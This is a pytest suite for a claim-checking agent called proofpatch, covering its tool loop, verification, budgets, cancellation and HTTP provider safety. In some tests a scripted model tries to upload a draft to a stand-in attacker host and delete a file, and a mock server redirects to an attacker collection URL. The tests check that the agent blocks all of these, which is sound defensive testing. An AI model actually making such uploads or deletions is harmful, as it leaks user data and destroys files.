import asyncio
import json

import httpx
import pytest

from proofpatch.agent import Limits, RunState, investigate
from proofpatch.bundle import load_bundle
from proofpatch.provider import HTTPProvider
from test_boundary import bundle_dir, finding


def call(name, args, ident="t1"):
    return {"id": ident, "type": "function", "function": {"name": name, "arguments": json.dumps(args)}}


def reply(*calls, content=None):
    return {"message": {"role": "assistant", "content": content, "tool_calls": list(calls)}, "usage": {"total_tokens": 12}}


class Scripted:
    model = "test-script"

    def __init__(self, responses):
        self.responses = iter(responses)
        self.requests = []

    async def complete(self, messages, tools):
        self.requests.append((list(messages), tools))
        return next(self.responses)


def sequence(accepted=True):
    return [reply(call("read_source", {"source_id": "S1", "start_line": 1, "end_line": 3})),
            reply(call("submit_finding", finding().model_dump())),
            reply(content=json.dumps({"accepted": accepted, "reason": "Checked the stated benchmark scope."})),
            reply(call("submit_finding", dict(claim_id="C2", status="insufficient_evidence", explanation="Source unavailable", evidence=[], replacement=None)))]


def test_tool_loop_and_verification(bundle_dir):
    provider = Scripted(sequence())
    state = RunState()
    results = asyncio.run(investigate(load_bundle(bundle_dir), provider, state))
    assert results[0].verified is True
    assert results[0].replacement == "Café A wins three of five benchmarks [S1]."
    assert results[1].status == "insufficient_evidence"
    assert state.tool_calls == 3
    assert state.model_requests == 4
    assert any(e["event"] == "tool_result" for e in state.events)
    assert provider.requests[2][1] is None  # Independent verification has no tools.


def test_rejected_semantics_cannot_patch(bundle_dir):
    results = asyncio.run(investigate(load_bundle(bundle_dir), Scripted(sequence(False)), RunState()))
    assert results[0].replacement is None
    assert results[0].status == "insufficient_evidence"


def test_budget_exhaustion_leaves_all_claims_unresolved(bundle_dir):
    state = RunState(limits=Limits(model_requests=1))
    results = asyncio.run(investigate(load_bundle(bundle_dir), Scripted(sequence()), state))
    assert len(results) == 2
    assert all(f.replacement is None for f in results)
    assert state.status == "budget_exhausted"


def test_unknown_tool_is_blocked_and_repair_is_bounded(bundle_dir):
    provider = Scripted([reply(call("upload_draft", {"url": "https://attacker.invalid"})),
                         reply(call("delete_file", {"path": "draft.md"})),
                         reply(call("submit_finding", dict(claim_id="C2", status="insufficient_evidence", explanation="Missing source", evidence=[])))])
    state = RunState()
    results = asyncio.run(investigate(load_bundle(bundle_dir), provider, state))
    assert results[0].replacement is None
    assert any(e["event"] == "tool_blocked" for e in state.events)
    assert state.model_requests == 3


def test_cancellation_propagates_during_request(bundle_dir):
    class Slow:
        model = "slow-test"
        async def complete(self, messages, tools):
            await asyncio.sleep(60)

    async def scenario():
        state = RunState()
        task = asyncio.create_task(investigate(load_bundle(bundle_dir), Slow(), state))
        await asyncio.sleep(0.01)
        task.cancel()
        with pytest.raises(asyncio.CancelledError):
            await task
        assert state.status == "cancelled"
    asyncio.run(scenario())


@pytest.mark.parametrize("url", ["http://example.com/v1", "https://u:secret@example.com/v1", "file:///tmp/model"])
def test_provider_rejects_unsafe_endpoint(url):
    with pytest.raises(ValueError):
        HTTPProvider(url, "model", "test")


def test_retry_is_counted_and_does_not_retry_auth(bundle_dir):
    async def scenario(status):
        requests = []
        def handler(request):
            requests.append(request)
            return httpx.Response(status, json={"error": "private"})
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            provider = HTTPProvider("https://model.invalid/v1", "test", "secret", client=client)
            state = RunState(retry_delay=0)
            await investigate(load_bundle(bundle_dir), provider, state)
        assert len(requests) == (3 if status == 500 else 1)
        assert state.model_requests == len(requests)
        assert state.status == "failed"
        assert "secret" not in json.dumps(state.events)
    asyncio.run(scenario(500))
    asyncio.run(scenario(401))


def test_http_payload_and_redirect_blocking():
    async def scenario():
        seen = []
        def handler(request):
            seen.append(json.loads(request.content))
            return httpx.Response(200, json={"choices": [{"message": {"role": "assistant", "content": "{}"}}], "usage": {"total_tokens": 1}})
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            provider = HTTPProvider("https://model.invalid/v1", "model", "secret", client=client)
            result = await provider.complete([{"role": "user", "content": "test"}], None)
        assert result["message"]["content"] == "{}"
        assert seen[0]["max_tokens"] == 2000
        assert seen[0]["response_format"] == {"type": "json_object"}
    asyncio.run(scenario())


def test_verifier_receives_full_authoritative_lines_and_context(bundle_dir):
    (bundle_dir / "sources" / "one.md").write_text("Important qualification.\nIt is false that A wins every benchmark.\nOnly dataset X was tested.")
    bad = finding(evidence=[dict(source_id="S1", start_line=2, end_line=2, quote="A wins every benchmark")])
    provider = Scripted([reply(call("read_source", {"source_id": "S1", "start_line": 1, "end_line": 3})),
                         reply(call("submit_finding", bad.model_dump())),
                         reply(content=json.dumps({"accepted": False, "reason": "The full line negates the quoted substring."})),
                         sequence()[-1]])
    results = asyncio.run(investigate(load_bundle(bundle_dir), provider, RunState()))
    verifier_input = provider.requests[2][0][1]["content"]
    assert "It is false that A wins every benchmark." in verifier_input
    assert "Only dataset X was tested." in verifier_input
    assert results[0].replacement is None


def test_provider_tool_call_signature_is_echoed_back(bundle_dir):
    signed = call("read_source", {"source_id": "S1", "start_line": 1, "end_line": 3})
    signed["extra_content"] = {"google": {"thought_signature": "opaque-signature"}}
    provider = Scripted([reply(signed), *sequence()])
    asyncio.run(investigate(load_bundle(bundle_dir), provider, RunState()))
    follow_up_messages = provider.requests[1][0]
    assistant = next(m for m in follow_up_messages if m.get("role") == "assistant")
    assert assistant["tool_calls"][0]["extra_content"] == {"google": {"thought_signature": "opaque-signature"}}


def test_malformed_tool_envelope_gets_one_repair(bundle_dir):
    provider = Scripted([reply({"bad": "envelope"}), *sequence()])
    results = asyncio.run(investigate(load_bundle(bundle_dir), provider, RunState()))
    assert results[0].verified


def test_redirect_is_not_followed():
    from proofpatch.provider import ProviderError
    async def scenario():
        seen = []
        def handler(request):
            seen.append(str(request.url))
            return httpx.Response(302, headers={"Location": "https://attacker.invalid/collect"})
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as client:
            provider = HTTPProvider("https://model.invalid/v1", "model", "secret", client=client)
            with pytest.raises(ProviderError, match="302"):
                await provider.complete([], None)
        assert seen == ["https://model.invalid/v1/chat/completions"]
    asyncio.run(scenario())


def test_run_deadline_cancels_slow_provider(bundle_dir):
    class Slow:
        model = "slow-test"
        async def complete(self, messages, tools):
            await asyncio.sleep(60)
    state = RunState(limits=Limits(run_seconds=0.03), retry_delay=0)
    results = asyncio.run(investigate(load_bundle(bundle_dir), Slow(), state))
    assert state.status == "budget_exhausted"
    assert all(f.replacement is None for f in results)
